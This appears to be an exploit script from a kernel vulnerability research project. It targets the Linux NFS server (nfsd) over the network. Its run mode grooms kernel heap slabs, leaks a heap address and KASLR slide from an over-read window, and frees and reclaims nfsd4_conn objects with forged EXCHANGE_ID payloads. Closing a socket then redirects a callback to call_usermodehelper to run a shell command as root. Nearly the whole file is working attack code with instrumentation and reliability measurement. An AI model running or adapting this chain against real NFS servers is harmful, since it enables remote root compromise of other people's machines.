#!/usr/bin/env python3
"""TF-D -- the independent "page+1 conn" route (inst-4).

WHY THIS FILE
  A live `nfsd4_conn` that already sits in the page FOLLOWING the victim's
  kmalloc-96 slot page gives, in ONE leaked window (a plain replay of an armed
  top slot, 4007 B of page+1):
    (a) its own ABSOLUTE heap address -- `cn_persession` (0x00/0x08) links it
        to the other conns of its session and `cn_xpt_user.list` (0x18/0x20)
        links it to `cn_xprt + 0x1e0`; those are raw kernel pointers, so a
        conn-shaped page+1 yields the page base without the in-page
        `cr_group_info` triplet (TF-2 §1.1) and without a leak of the session;
    (b) `cn_xpt_user.callback` (0x28).  MEASURED, and this is the correction
        this file exists for: on 5.10.0-46-cloud-amd64 `nfsd` is a MODULE
        (`t nfsd4_conn_lost [nfsd]`, 0xffffffffc0ae5e10 in the run of
        2026-11-28), so this pointer is a *module* pointer (0xffffffffc0..),
        NOT a kernel .text pointer and NOT a KASLR slide.  The exploit's
        payload needs `.text` (call_usermodehelper_exec_work) and rodata
        ("/bin/sh"), so the slide still has to come from the same window's
        text words when the page carries some -- measured here.
  The rest of the chain is the TF-6/TF-B one, with correction #1 (free with a
  one-op DESTROY_SESSION of a forged vehicle, never a SEQUENCE):

    A, A+0x40, A+0x80   freed (ascending slot index == descending address)
    name_A/S/T          EXCHANGE_ID owner names, LIFO, on pre-connected sockets
    close(fd of A)      XPT_CLOSE -> svc_delete_xprt -> call_xpt_users ->
                        (*(A+0x28))(A+0x18) == call_usermodehelper_exec_work

MODES
  peek   one groomed victim + a kcore census of page+1 (iteration loop)
  rate   N victims: remote-only detection vs kcore truth, Wilson CI
  run    groom -> conn -> slide -> 3 x kfree -> 3 names -> close -> helper

KNOBS (env)
  FILL GUARD SAC NCONN NCS PRIME(=null|unix) TF_VICTIMS ARM_OT
  TRACE_BINDS(=1: incremental fd<->conn-address map, one replay per bind)
  TF_KC(=1 instrument: kcore/kallsyms, never a decision) KC_EVERY
  TF_SLIDE_FORCE(=truth|<hex>: INSTRUMENT ONLY) TF_NO_TRIGGER
  TF_PROOF TF_CMD BOOT_ID TF_LIVE_JSONL

USAGE
  sudo -n TF_KC=1 BOOT_ID=k1 python3 ./tf2_page1.py 10.0.3.50 2049 peek
  sudo -n TF_KC=1 BOOT_ID=r1 python3 ./tf2_page1.py 10.0.3.50 2049 rate
  sudo -n TF_KC=1 TF_SLIDE_FORCE=truth BOOT_ID=e1 \\
      python3 ./tf2_page1.py 10.0.3.50 2049 run
"""
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
for _p in (HERE, ROOT):
    if _p not in sys.path:
        sys.path.insert(0, _p)

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST",
                                                           "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT",
                                                                "2049"))
MODE = sys.argv[3] if len(sys.argv) > 3 else os.environ.get("TF_MODE", "rate")

FILL = int(os.environ.get("FILL", "512"))
GUARD = os.environ.get("GUARD", "1") not in ("0", "no", "false")
SAC = os.environ.get("SAC", "1") not in ("0", "no", "false")
NCONN = int(os.environ.get("NCONN", "48"))       # conns bound to the victim session
NCS = int(os.environ.get("NCS", "0"))            # conns on singleton sessions
PRIME = os.environ.get("PRIME", "null")
VICTIMS = int(os.environ.get("TF_VICTIMS", "40"))
WARM = int(os.environ.get("WARM", "0"))       # 42-slot sessions primed 14 gids, before the victim
ARM_OT = int(os.environ.get("ARM_OT", "0xF00"), 0)   # writer page offset
ARM_SUCC = ARM_OT + 0x60
TRACE_BINDS = os.environ.get("TRACE_BINDS", "0") in ("1", "yes", "true")
PRE = os.environ.get("PRE", "1") in ("1", "yes", "true")
CONNS_WHEN = os.environ.get("CONNS_WHEN", "after")   # after|before the victim session
_HOME = None                                          # the conn home session   # connect the sockets before the session
KC_EVERY = int(os.environ.get("KC_EVERY", "8"))
KEEP_SESS = os.environ.get("KEEP_SESS", "0")
FORCE = os.environ.get("TF_SLIDE_FORCE", "")
NO_TRIGGER = os.environ.get("TF_NO_TRIGGER", "0") in ("1", "yes", "true")
BOOT_ID = os.environ.get("BOOT_ID", "p1%d" % int(time.time()))
JSONL = os.environ.get("TF_LIVE_JSONL",
                       os.path.join(HERE, "tf2_page1_%s.jsonl" % BOOT_ID))
os.environ["TF_LIVE_JSONL"] = JSONL
os.environ["BOOT_ID"] = BOOT_ID
_argv = list(sys.argv)
sys.argv = [sys.argv[0], HOST, str(PORT), "march"]      # not "endgame"/"probe"

import tf_live_endgame as E                                # noqa: E402
import zf_exploit3 as Z                                    # noqa: E402
import zf_exploit5 as Z5                                   # noqa: E402
import chain2 as C2                                        # noqa: E402
import tf_callback_model as M                              # noqa: E402

sys.argv = _argv
E.MODE = MODE
rec = E.rec
C64 = C2.C64_SIZE
CN = C2.CN_SIZE
C64_FREEPTR = C2.C64_FREEPTR
SLOTS = Z.MAXREQS                                          # 42
PAGE1_OFF = None                                           # computed per arm


def log(msg=""):
    print("%7.2fs %s" % (time.time() - E.T0, msg), flush=True)


def hx(v):
    return None if v is None else "%#x" % v


def slide_truth():
    return E._slide_truth()


# --------------------------------------------------------------------- conns
def bind_on(ch, c, sid, label):
    """BIND_CONN_TO_SESSION on an already connected transport -> one
    kmalloc-64 nfsd4_conn (its TCP/xprt allocations happened earlier)."""
    try:
        st, rb, _f = c.call(Z.compound(b"", [Z.p32(Z.OP_BIND_CONN) + sid
                                            + Z.p32(1) + Z.p32(0)]),
                            label="bind")
        ops = Z.walk(rb)[1]
    except Exception as exc:                              # noqa: BLE001
        try:
            c.close()
        except Exception:                                 # noqa: BLE001
            pass
        return None, repr(exc)[:120]
    if st == Z.E_OK and ops and not ops[0][1]:
        return c, None
    return None, "%s/%s" % (Z.status_name(st), (ops[0][1] if ops else None))


def bind_conn(ch, sid, label):
    c = Z.Transport(HOST, PORT, ch.stats, "b" + label)
    ok, why = bind_on(ch, c, sid, label)
    if ok is None:
        c.close()
    return ok, why


def arm_top(ch, sid, offmap, ot=ARM_OT):
    """Arm the writer at page offset `ot` (100 B copy fits) whose successor is
    at ot+0x60.  A successor at 0xF60 exposes 4007 B of page+1."""
    idx_of = {o: i for i, o in offmap.items()}
    t, w = idx_of.get(ot + Z.SLOT_STRIDE), idx_of.get(ot)
    Z.need(w is not None and t is not None, "no mapped pair at %#x", ot)
    if ch.succ_of(sid).get(w) != t:
        Z.need(ch.discover_pair(sid, w, SLOTS) == t,
               "pair %d->%d not mark-proven", w, t)
    ch.arm_candidate(sid, w)
    return w, t


def p1_window(ch, sid, t, label="p1"):
    """Replay the armed top slot -> (blob, page+1 bytes, page+1 blob offset).

    The successor sits at 0xf60 (the wire map is a bijection), so no slot
    record is visible above it: the geometry vote has nothing to say here and
    the window is trusted on the map alone (kcore checks it in `census`)."""
    blob, full = E.replay_window(ch, sid, t, label=label)
    geo, nrec = E.geometry_off(blob)
    Z.need(nrec == 0 or geo == Z.SLOT_TOP_OFF,
           "%s: %d record(s) above the armed slot (geometry %s), expected 0",
           label, nrec, hx(geo))
    off = Z.next_page_off(Z.SLOT_TOP_OFF)
    return blob, blob[off:], off


def scan_conns(P1):
    """conn-shaped 0x40 chunks of page+1 (remote-only predicate)."""
    out = []
    for o in range(0, len(P1) - CN + 1, C64):
        c = C2.is_conn(P1, o)
        if c:
            c["o"] = o
            out.append(c)
    return out


def max_run(cands):
    ks = sorted(c["o"] // C64 for c in cands)
    best = cur = 0
    prev = None
    for k in ks:
        cur = cur + 1 if (prev is not None and k == prev + 1) else 1
        best = max(best, cur)
        prev = k
    return best


def derive_base(P1, cands):
    """page+1 base from cn_persession links that land on a visible conn."""
    votes = {}
    for c in cands:
        for par in ("pers", "persp"):
            p = c[par]
            if not C2.canon(p):
                continue
            lo = p & 0xFFF
            if lo % C64 or lo + CN > len(P1):
                continue
            if C2.is_conn(P1, lo) is None:
                continue
            b = p - lo
            votes[b] = votes.get(b, 0) + 1
    if not votes:
        return None, 0, {}
    b, n = max(votes.items(), key=lambda kv: kv[1])
    return b, n, votes


def pick_triple(P1, cands, base):
    """lowest run A,A+0x40,A+0x80 of conns with `base` known and room for the
    payload (A+0x80+0x40 <= page end)."""
    ks = {c["o"] // C64 for c in cands}
    cbs = {c["o"] // C64: c["cb"] for c in cands}
    for k in sorted(ks):
        if k + 2 not in ks or k + 1 not in ks:
            continue
        if (k * C64) + 0x80 + CN > 0x1000:
            continue
        if not (cbs[k] == cbs[k + 1] == cbs[k + 2]):
            continue
        a = None if base is None else base + k * C64
        return dict(k=k, A=a, S=None if a is None else a + C64,
                    T=None if a is None else a + 2 * C64, cb=cbs[k])
    return None


def text_vote(blob, P1):
    """The stock pass-1 slide vote on the same window (kernel .text only)."""
    lo, hi = 0xFFFF_FFFF_8000_0000, 0xFFFF_FFFF_C000_0000
    n_txt = sum(1 for i in range(0, len(P1) - 8, 8)
                if lo <= struct.unpack_from("<Q", P1, i)[0] < hi)
    out = dict(text_words=n_txt, slide=None, hits=None, words=None, reason=None)
    for tag, buf in (("p1", P1), ("blob", blob)):
        try:
            s, info = Z.vote_slide(buf, "default", blind=False)
        except Exception as exc:                          # noqa: BLE001
            out["err_" + tag] = repr(exc)[:100]
            continue
        out["vote_" + tag] = dict(slide=hx(s), hits=info.get("best_hits"),
                                  words=info.get("n_words"),
                                  second=info.get("second"),
                                  reason=info.get("reason"))
        if s is not None and out["slide"] is None:
            out.update(slide=s, hits=info.get("best_hits"),
                       words=info.get("n_words"), reason="vote_" + tag)
    return out


# ------------------------------------------------------------------- the groom
def warm_cache(ch):
    """Drain the kmalloc-64 cache's partial list: only then does SLUB ask the
    buddy for fresh pages, and a fresh page allocated right after the victim's
    slot page is what puts our conns in page+1 (xvm_rate's pre=48 groom)."""
    t0 = time.time()
    for i in range(WARM):
        try:
            wsid, _c, _r = ch.cn.create_session(Z.MAXRESP_CACHED, SLOTS,
                                                "warm%02d" % i)
        except Exception as exc:                          # noqa: BLE001
            rec("warm_stop", i=i, why=repr(exc)[:120])
            break
        ident = ch.new_ident("w%03d" % i)
        ch.idents.append(ident)
        ch.prime_victim(wsid, SLOTS, ident)
    rec("warm", sessions=WARM, seconds=round(time.time() - t0, 2))


def groom_victim(ch, k, trace=False):
    errs0 = []
    """fill96 -> guard+sacrifice -> victim session -> conn spray -> prime ->
    discover -> wire map -> arm the top writer.  Returns a dict."""
    if k == 0:
        ch.fill96(why="before the page+1 victims")
        if WARM:
            warm_cache(ch)
    early = []
    if CONNS_WHEN == "before":
        global _HOME
        if _HOME is None:
            _HOME = ch.cn.create_session(Z.MAXRESP_CACHED, 4, "connhome")[0]
            rec("connhome", sid=_HOME.hex())
        # The buddy hands out order-0 pages *downwards* (measured: page+1 of a
        # fresh slot page is a page allocated just before it), so a kmalloc-64
        # page allocated immediately before CREATE_SESSION(victim) becomes
        # page+1.  The conns therefore go to a home session first.
        pre0 = [Z.Transport(HOST, PORT, ch.stats, "e%02d" % i)
                for i in range(NCONN)]
        for i, c in enumerate(pre0):
            ok, why = bind_on(ch, c, _HOME, "e%02d" % i)
            if ok is None:
                errs0.append("early %d: %s" % (i, why))
                break
            early.append(ok)
        rec("early_conns", made=len(early), errs=errs0[:3])
    pre = []
    if PRE and CONNS_WHEN != "before":
        pre = [Z.Transport(HOST, PORT, ch.stats, "pre%02d" % i)
               for i in range(NCONN)]
    sid, cached, reqs = ch.new_slot_session(Z.MAXRESP_CACHED, SLOTS, "victim")
    Z.need(cached == Z.MAXRESP_CACHED and reqs >= SLOTS,
           "victim %d: granted cached=%d maxreqs=%d", k, cached, reqs)
    ident = ch.new_ident("v%03d" % k)
    ch.idents.append(ident)
    # -- the wire map first: it needs the slots, not page+1 ------------------
    if PRIME == "unix":
        ok = ch.prime_victim(sid, SLOTS, ident)
    else:
        ok = ch.prime_null(sid, SLOTS)
    Z.need(ok >= SLOTS - 2, "victim %d: only %d/%d slots primed", k, ok, SLOTS)
    succ = {i: None for i in range(SLOTS)}
    ch.succm[sid] = succ
    ch.pairs[sid] = []
    ch.discover(sid, SLOTS, succ)
    offmap, _b, info = E.wire_map(ch, sid, SLOTS)
    Z.need(offmap is not None, "victim %d: no wire map (%s)", k, info)
    ch.map_offsets(sid, offmap)
    w, t = arm_top(ch, sid, offmap)
    blob, P1, off = p1_window(ch, sid, t)
    rec("groom", k=k, sid=sid.hex(), pairs=sum(1 for x in succ.values()
                                               if x is not None),
        anchor_w=w, anchor_t=t, page1_off=off, page1_bytes=len(P1),
        base_before=hx(derive_base(P1, scan_conns(P1))[0]))
    # -- the conn spray -----------------------------------------------------
    socks, offs, errs = [], [], list(errs0)
    prev = P1
    for i in range(NCONN + NCS):
        label = "c%02d" % i
        target = sid
        if i >= NCONN:
            try:
                target, _c, _r = ch.cn.create_session(Z.MAXRESP_CACHED, 1,
                                                      "csess%02d" % i)
            except Exception as exc:                      # noqa: BLE001
                errs.append(repr(exc)[:80])
                break
        c, why = bind_on(ch, pre[i], target, label) if i < len(pre) \
            else bind_conn(ch, target, label)
        if c is None:
            errs.append("bind %d: %s" % (i, why))
            break
        socks.append((c, target))
        if TRACE_BINDS:
            try:
                _b2, cur, _o = p1_window(ch, sid, t, label="trc%02d" % i)
            except Z.Abort as exc:
                offs.append(None)
                errs.append("trace %d: %s" % (i, str(exc)[:60]))
                continue
            new = [o for o in range(0, len(cur) - CN + 1, C64)
                   if C2.is_conn(cur, o) and C2.is_conn(prev, o) is None]
            offs.append(new[0] if len(new) == 1 else None)
            prev = cur
            rec("bind_trace", i=i, off=E.hx(offs[-1]), n_new=len(new))
    blob, P1, off = p1_window(ch, sid, t, label="p1f")
    socks = [(c, _HOME) for c in early] + socks
    return dict(sid=sid, ident=ident, offmap=offmap, t=t, w=w, blob=blob,
                P1=P1, off=off, socks=socks, offs=offs, errs=errs)


# --------------------------------------------------------------- the census
def _is_ours_gi(chunk, idents):
    try:
        return Z.decode_any(chunk, idents) is not None
    except C2.Refuse:
        return False


def census(ch, v, k=0):
    """remote-only reading + (TF_KC) kcore truth of the same page."""
    P1 = v["P1"]
    cands = scan_conns(P1)
    base, votes, allv = derive_base(P1, cands)
    trip = pick_triple(P1, cands, base)
    tv = text_vote(v["blob"], P1)
    d = dict(kind="p1", k=k, sid=v["sid"].hex(), n_conn=len(cands),
             run=max_run(cands), base=hx(base), base_votes=votes,
             base_cands={hx(a): n for a, n in allv.items()},
             triple=(None if trip is None else dict(k=trip["k"],
                                                    A=hx(trip["A"]))),
             cb=(None if not cands else hx(cands[0]["cb"])),
             cb_set=sorted({hx(c["cb"]) for c in cands}),
             pers_ok=sum(1 for c in cands if c["pers_ok"]),
             singleton=sum(1 for c in cands if c["singleton"]),
             n_socks=len(v["socks"]),
             text_words=tv["text_words"], slide=hx(tv["slide"]),
             slide_exact=(None if (tv["slide"] is None or slide_truth() is None)
                          else (tv["slide"] == slide_truth())),
             slide_hits=tv["hits"], slide_reason=tv["reason"], errs=v["errs"][:4])
    # shape of the visible chunks: zero | conn | gi_ours | other
    kinds = {}
    for o in range(0, len(P1) - CN + 1, C64):
        c = C2.is_conn(P1, o)
        if c:
            kk = "conn"
        elif P1[o:o + CN] == bytes(CN):
            kk = "zero"
        elif _is_ours_gi(P1[o:o + CN], ch.idents[-3:]):
            kk = "gi_ours"
        else:
            kk = "other"
        kinds[kk] = kinds.get(kk, 0) + 1
    d["kinds"] = kinds
    d["p1_head"] = P1[:64].hex()
    d["p1_q0"] = [hx(struct.unpack_from("<Q", P1, 8 * i)[0])
                  for i in range(0, 8)]
    rec(**d)
    if E.KCX.on and KC_EVERY and (k % KC_EVERY) == 0:
        sl = E.KCX.sess(v["sid"])
        if sl:
            slot0 = E.KCX.q(sl + 176)
            page = slot0 & ~0xFFF
            p1 = page + 0x1000
            mem = E.KCX.read(p1, 0x1000)
            vis = mem[:len(P1)]
            eq = sum(1 for a, b in zip(P1, vis) if a == b)
            kc = []
            for o in range(0, 0xFC0, C64):
                c = C2.is_conn(mem, o)
                if c:
                    kc.append(o)
            neigh = []
            for d in range(-3, 4):
                pg = page + 0x1000 * d
                try:
                    m = E.KCX.read(pg, 0x1000)
                except ValueError:
                    neigh.append(dict(d=d, why="unmapped"))
                    continue
                cs = [o for o in range(0, 0xFC0, C64) if C2.is_conn(m, o)]
                neigh.append(dict(d=d, page=hx(pg), conns=len(cs),
                                  inuse=E.KCX.page(pg),
                                  q=[hx(struct.unpack_from("<Q", m, 8 * i)[0])
                                     for i in (0, 4, 5, 6)]))
            rec("kc_neigh", k=k, slot_page=hx(page), neigh=neigh)
            view = Z.PageView(v["blob"], v["off"], p1, ch.idents)
            rec("kc_page", k=k, slot_page=hx(page), page1=hx(p1),
                blob_exact=eq, blob_len=len(P1),
                kc_conns=len(kc), kc_offs=[E.hx(o) for o in kc[:6]],
                kc_census=view.census(), kc_inuse=E.KCX.page(p1),
                base_ok=(base == p1), cb_sym=hx(E.SYMS.get("nfsd4_conn_lost")),
                cb_match=(bool(kc) and E.SYMS.get("nfsd4_conn_lost")
                          == C2.q64(mem, kc[0] + C2.CN_CB)))
            if base is not None and base == p1:
                # the pointer-derived address of the first conn, checked
                a = base + kc[0] if kc else None
                rec("kc_addr", k=k, A=hx(a),
                    is_conn=(E.KCX.read(a, CN) == mem[kc[0]:kc[0] + CN])
                    if a else None,
                    xp=hx(C2.q64(mem, kc[0] + C2.CN_XPRT)) if kc else None,
                    head_is_u=(E.KCX.q(C2.q64(mem, kc[0] + C2.CN_XPRT)
                                       + C2.XPT_USERS_OFF) == a + C2.CN_NX)
                    if (a and E.KCX.canon(C2.q64(mem, kc[0] + C2.CN_XPRT)))
                    else None)
        else:
            rec("kc_page", k=k, why="session not found in kcore")
    return d, cands, base, trip, tv


# -------------------------------------------------------------------- rates
def summary(rows):
    n = len(rows)
    def rate(pred):
        k = sum(1 for r in rows if pred(r))
        p, lo, hi = Z.wilson(k, n) if n else (0.0, 0.0, 0.0)
        return dict(k=k, n=n, pct=round(100.0 * p, 1), ci=[round(100 * lo, 1),
                                                           round(100 * hi, 1)])
    out = dict(
        n=n,
        conn_any=rate(lambda r: r["n_conn"] > 0),
        conn_run1=rate(lambda r: r["run"] >= 1),
        conn_run2=rate(lambda r: r["run"] >= 2),
        conn_run3=rate(lambda r: r["run"] >= 3),
        base_known=rate(lambda r: r["base"] is not None),
        usable=rate(lambda r: r["triple"] is not None),
        text_words=rate(lambda r: (r["text_words"] or 0) > 0),
        slide_vote=rate(lambda r: r["slide"] is not None),
        slide_exact=rate(lambda r: r["slide_exact"] is True),
        slide_false=rate(lambda r: r["slide_exact"] is False),
        joint=rate(lambda r: r["triple"] is not None and r["slide"] is not None),
    )
    return out


def sanitize(ch, sid):
    """Rewrite every slot's cred with an AUTH_NULL one (gi=0, principal=0).

    Discovery can mark a slot it never disarms (kind 'tail'/'ambiguous' on a
    page that is not fully ours), which leaves `cr_group_info = GROUP_INFO`;
    destroying that session then faults in put_group_info() (measured twice:
    nfsd4_put_session_locked+0x107, CR2=fffffe0000000008).  A cachethis=0
    store per slot replaces the cred, whatever the escaped mark did."""
    n = 0
    for k in range(SLOTS):
        st, _q, _t = E.store_sweep(ch, sid, k, b"", "sanitize", 0)
        if st == Z.E_OK:
            n += 1
    return n


def disarm_sid(ch, sid):
    """Leave every slot of `sid` with gi=0 before anything may free its creds.

    The arm and the 21 B mark both write GROUP_INFO into the successor's
    `cr_group_info`; `free_svc_cred -> put_group_info(GROUP_INFO)` then
    decrements a byte of the read-only cpu_entry_area and the nfsd thread
    oopses inside the client lock (measured 2026-11-28: #PF at
    nfsd4_put_session_locked+0x107, CR2=fffffe0000000008, then soft lockups).
    A 100 B disarm store leaves gi=0."""
    left = 0
    for a in list(ch.armed_log):
        if a["sid"] != sid:
            continue
        try:
            st = ch.store(a["sid"], a["w"], Z.build_disarm(), "disarm_teardown",
                          succ_idx=a.get("t"))
        except (Z.Abort, C2.Refuse) as exc:
            log("[!] teardown disarm of w=%s failed: %s" % (a.get("w"), exc))
            left += 1
            continue
        if st in Z.STORE_TOLERANT:
            ch.armed_log = [x for x in ch.armed_log
                            if not (x["sid"] == a["sid"] and x["w"] == a["w"])]
        else:
            left += 1
    return left


def cleanup(ch, v):
    """No corruption has happened in `rate` mode: disarm, close the conn
    sockets, then destroy the victim session (frees its slot page again)."""
    if not v:
        return
    t0 = time.time()
    left = disarm_sid(ch, v["sid"])
    t1 = time.time()
    coarse = sanitize(ch, v["sid"]) if KEEP_SESS not in ("1", "yes", "true") \
        else None
    t1 = time.time()
    for c, _t in v["socks"]:
        try:
            c.close()
        except Exception:                                 # noqa: BLE001
            pass
    t2 = time.time()
    st = None
    if KEEP_SESS not in ("1", "yes", "true"):
        try:
            st, body, _f = ch.cn.call([Z.p32(Z.OP_DESTROY) + v["sid"]],
                                      label="vi_destroy")
            st = Z.walk(body)[0]
        except Exception as exc:                          # noqa: BLE001
            st = repr(exc)[:80]
    rec("cleanup", sid=v["sid"].hex(), left_armed=left, sanitized=coarse,
        destroy=st,
        disarm_s=round(t1 - t0, 2), close_s=round(t2 - t1, 2),
        destroy_s=round(time.time() - t2, 2))


def mode_rate(ch):
    rows = []
    for k in range(VICTIMS):
        try:
            v = groom_victim(ch, k)
        except (Z.Abort, C2.Refuse) as exc:
            rec("victim_skip", k=k, why=str(exc)[:200])
            continue
        d, _c, _b, _t, _tv = census(ch, v, k)
        rows.append(d)
        if os.environ.get("KEEP", "0") not in ("1", "yes", "true"):
            cleanup(ch, v)
        log("[R] %d/%d: conns=%d run=%d base=%s triple=%s text=%d slide=%s"
            % (k + 1, VICTIMS, d["n_conn"], d["run"], d["base"],
               d["triple"], d["text_words"], d["slide"]))
    s = summary(rows)
    rec("rate", **s)
    log("[R] rate: %s" % json.dumps(s, sort_keys=True))
    return 0


# ------------------------------------------------------------------ endgame
def park_fds(socks, why=""):
    """A keeper child holds every socket, so this process may exit without a
    close (a close of a socket whose conn chunk now holds a payload would run
    call_xpt_users on our bytes)."""
    fds = [c.t.s.fileno() for c, _t in socks if not c.closed]
    pid = os.fork()
    if pid == 0:
        try:
            while True:
                time.sleep(3600)
        except BaseException:                             # noqa: BLE001
            os._exit(0)
    rec("park", pid=pid, fds=len(fds), why=why)
    log("[T] parked %d fd(s) in pid %d (%s)" % (len(fds), pid, why))
    return pid


def mode_run(ch):
    ch.p0()
    v = trip = base = None
    for k in range(VICTIMS):
        try:
            v = groom_victim(ch, k)
        except (Z.Abort, C2.Refuse) as exc:
            rec("victim_skip", k=k, why=str(exc)[:200])
            continue
        d, cands, base, trip, tv = census(ch, v, k)
        if trip is None:
            log("[T] victim %d: no usable A/S/T (conns=%d run=%d)"
                % (k, d["n_conn"], d["run"]))
            continue
        if tv["slide"] is None and not FORCE:
            log("[T] victim %d: conn triple at %s but no slide in the window"
                % (k, hx(trip["A"])))
            continue
        break
    Z.need(trip is not None, "no victim with a usable page+1 conn triple")
    A, S, T = trip["A"], trip["S"], trip["T"]
    sid, t = v["sid"], v["t"]
    rec("target", k=k, A=hx(A), S=hx(S), T=hx(T), page1=hx(base),
        cb=hx(trip["cb"]), slide=hx(tv["slide"]), truth=hx(slide_truth()))

    # -- instrument: the address, the callback, the xprt back-pointer --------
    if E.KCX.on:
        raw = E.KCX.read(A, CN)
        cb = struct.unpack_from("<Q", raw, C2.CN_CB)[0]
        xp = struct.unpack_from("<Q", raw, C2.CN_XPRT)[0]
        ses = struct.unpack_from("<Q", raw, C2.CN_SES)[0]
        rec("kc_target", window_exact=(raw == v["P1"][trip["k"] * C64:
                                                    trip["k"] * C64 + CN]),
            cb=hx(cb), cb_sym=hx(E.SYMS.get("nfsd4_conn_lost")),
            cb_is_module=C2.in_mod(cb), cb_mod_off=hx(
                cb - (E.SYMS.get("nfsd4_conn_lost") or 0)),
            xp=hx(xp), head_is_u=(E.KCX.q(xp + C2.XPT_USERS_OFF) == A + CN),
            ses=hx(ses), se_conns_next=hx(E.KCX.q(ses + C2.SE_CONNS_OFF)),
            pers=hx(C2.q64(v["P1"], trip["k"] * C64 + C2.CN_PERS)),
            persp=hx(C2.q64(v["P1"], trip["k"] * C64 + C2.CN_PERS_PREV)),
            page=E.KCX.page(A))

    # -- slide ---------------------------------------------------------------
    slide = None
    if FORCE:
        slide = slide_truth() if FORCE == "truth" else int(FORCE, 0)
        rec("slide_forced", slide=hx(slide), src=FORCE, truth=hx(slide_truth()))
    else:
        slide = tv["slide"]
        rec("slide_vote", slide=hx(slide), hits=tv["hits"],
            words=tv["words"], reason=tv["reason"], truth=hx(slide_truth()))
    Z.need(slide is not None, "no slide")
    if slide_truth() is not None:
        Z.need(slide == slide_truth(), "slide %#x != truth %#x", slide,
               slide_truth())

    cb = C2.KTEXT + slide + C2.CUMH_OFF
    sh = C2.KTEXT + slide + C2.SH_OFF
    name_A, name_S, name_T = M.build_payload(A, cb, sh, E.CMD.encode(),
                                             links="self", stamp=(A >> 8) & 0xFF
                                             or 0x5A, wait=M.UMH_WAIT_PROC,
                                             probe_ngroups=2)
    rec("payloads", A=name_A.hex(), S=name_S.hex(), T=name_T.hex(),
        cb=hx(cb), path=hx(sh), cmd=E.CMD)

    # -- the vehicle: 3 forged principals, ONE DESTROY -----------------------
    veh = E.build_vehicle(ch, "vehP1")
    vp = E.vehicle_plan(veh)
    E.vehicle_forge(ch, veh, vp, [T, S, A])      # ascending index == free order
    E.vehicle_verify(ch, veh, vp)
    E.vehicle_disarm(ch, veh)
    if E.KCX.on:
        for g in (T, S, A):
            rec("kc_pre_free", addr=hx(g), raw=E.KCX.read(g, CN).hex()[:48])
    E.vehicle_destroy(ch, veh)
    time.sleep(0.05)
    if E.KCX.on:
        for g, lab in ((T, "T"), (S, "S"), (A, "A")):
            raw = E.KCX.read(g, CN)
            fp = struct.unpack_from("<Q", raw, C64_FREEPTR)[0]
            rec("kc_freed", label=lab, addr=hx(g),
                freed=(not E.KCX.canon(fp) and fp != 0), fp=hx(fp))

    # -- 3 names, LIFO: A, S, T ---------------------------------------------
    nm = [Z.Transport(HOST, PORT, ch.stats, "nm%d" % i) for i in range(3)]
    for sock, nmb, lab in zip(nm, (name_A, name_S, name_T), "AST"):
        st, ost = E.xid(sock, nmb, label="name_" + lab)
        rec("reclaim", label=lab, rpc=st, status=ost)
        Z.need(ost in (0, None), "EXCHANGE_ID %s -> %s", lab, ost)
        time.sleep(0.02)
    if E.KCX.on:
        for g, nmb, lab in ((A, name_A, "A"), (S, name_S, "S"),
                            (T, name_T, "T")):
            raw = E.KCX.read(g, CN)
            rec("kc_place", label=lab, addr=hx(g), exact=(raw == nmb),
                eq=sum(1 for a, b in zip(raw, nmb) if a == b))

    # -- wire verification: the window is a read of that very page ----------
    try:
        _b3, P1b, _o3 = p1_window(ch, sid, t, label="post")
        ok = {}
        for g, nmb, lab in ((A, name_A, "A"), (S, name_S, "S"),
                            (T, name_T, "T")):
            o = trip["k"] * C64 + (g - A)
            ok[lab] = (P1b[o:o + CN] == nmb)
        rec("post_window", **ok, ok=all(ok.values()))
    except (Z.Abort, C2.Refuse) as exc:
        rec("post_window", ok=None, why=str(exc)[:160])
        ok = {}
    # post-gate oracle on A (probe-friendly layout) is optional: chunk A's
    # +0x04 must read ngroups=2 and +0x08 two sorted gids.
    mA = None
    try:
        gidsA = list(struct.unpack_from("<%dI" % 2, name_A, 8))
        mA, stA = E.oracle(ch, sid, v["w"], t, A, 0x7777, 0x8888, gidsA,
                           "post_A")
        rec("post_gate", A_at_P=mA, status=stA)
    except (Z.Abort, C2.Refuse) as exc:
        rec("post_gate", A_at_P=None, why=str(exc)[:160])
    if not ok.get("A", False) and mA is not True:
        rec("gate", ok=False, why="chunk A does not hold name_A: refusing to "
            "close any socket")
        return 5

    # -- the fd of A (incremental bind map) ---------------------------------
    fd_A = None
    for (c, _tg), o in zip(v["socks"], v["offs"]):
        if o is not None and base is not None and base + o == A:
            fd_A = c
            break
    rec("fd_A", found=fd_A is not None,
        n_traced=sum(1 for o in v["offs"] if o is not None))
    park_fds(v["socks"], "keep every conn socket open")
    if NO_TRIGGER:
        rec("trigger", skipped=True)
        return 0
    Z.need(fd_A is not None, "the fd of A was not identified: refusing to "
           "close a socket (a wrong close runs call_xpt_users on a payload "
           "chunk S/T -> ud2)")
    log("[T] close(fd of A) -> XPT_CLOSE -> call_xpt_users -> exec_work")
    fd_A.close()
    t0 = time.time()
    proof = None
    for _ in range(80):
        time.sleep(0.1)
        if os.path.exists(E.PROOF):
            try:
                with open(E.PROOF) as fh:
                    txt = fh.read().strip()
            except OSError:
                continue
            if txt:
                proof = txt
                break
    rec("trigger", closed=True, latency=round(time.time() - t0, 3),
        proof=proof)
    if proof:
        log("[ROOT] %s" % proof.replace("\n", " | ")[:300])
    return 0 if proof else 6


def mode_peek(ch):
    v = groom_victim(ch, 0, trace=TRACE_BINDS)
    d, cands, base, trip, tv = census(ch, v, 0)
    for c in cands[:8]:
        rec("conn", o=hx(c["o"]), addr=hx(None if base is None
                                          else base + c["o"]),
            cb=hx(c["cb"]), xp=hx(c["xp"]), ses=hx(c["ses"]),
            pers=hx(c["pers"]), persp=hx(c["persp"]), nx=hx(c["nx"]),
            pr=hx(c["pr"]), pers_ok=c["pers_ok"], singleton=c["singleton"])
    if E.KCX.on:
        sl = E.KCX.sess(v["sid"])
        if sl:
            page = E.KCX.q(sl + 176) & ~0xFFF
            mem = E.KCX.read(page + 0x1000, 0x1000)
            rec("kc_dump", page1=hx(page + 0x1000),
                exact=sum(1 for a, b in zip(v["P1"], mem[:len(v["P1"])])
                          if a == b),
                inuse=E.KCX.page(page + 0x1000),
                nfsd_text=hx(E.SYMS.get("nfsd4_conn_lost")),
